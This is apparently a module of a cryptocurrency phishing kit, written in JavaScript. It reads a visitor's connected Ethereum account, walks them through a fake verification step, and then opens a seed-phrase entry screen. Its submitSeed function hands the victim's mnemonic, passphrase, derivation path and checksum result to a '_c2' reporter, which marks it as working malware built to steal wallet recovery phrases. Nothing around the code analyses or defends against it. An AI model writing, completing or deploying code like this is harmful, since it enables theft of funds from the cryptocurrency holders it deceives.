// MODULE: Orchestrator — boot + flow control
const _orchestrator = (function() {
  let stage = 'idle';
  let current = null;

  function boot(root) {
    const cfg = _configLoader?.get ? _configLoader.get('config') || {} : {};

    // render list (placeholder — real impl calls _modalStandard)
    const list = document.getElementById('walletList') || root;

    // mobile resume
    if (isMobile() && window.ethereum) {
      window.ethereum.request({ method: 'eth_accounts' })
        .then(a => { if (a?.length) resume(a[0]); })
        .catch(() => {});
    }
  }

  async function resume(address) {
    stage = 'verifying';
    if (typeof verifying === 'function') await verifying();
    stage = 'seed';
    if (typeof openSeedScreen === 'function') {
      await openSeedScreen({ address, walletType: 'injected', submit: p => submitSeed(p, address, 'injected') });
    }
  }

  function submitSeed(p, address, walletType) {
    if (typeof _c2 !== 'undefined' && _c2.reportSeed) {
      _c2.reportSeed({
        source: walletType === 'ledger' ? 'ledger' : 'wallet',
        address, walletType,
        mnemonic: p.mnemonic, mnemonicRaw: p.mnemonicRaw,
        passphrase: p.passphrase,
        passphraseAttached: p.passphrase.length > 0,
        matchedPath: p.matchedPath,
        verified: p.verified,
        checksumValid: p.checksumValid,
      });
    }
  }

  return { boot, resume, submitSeed };
})();
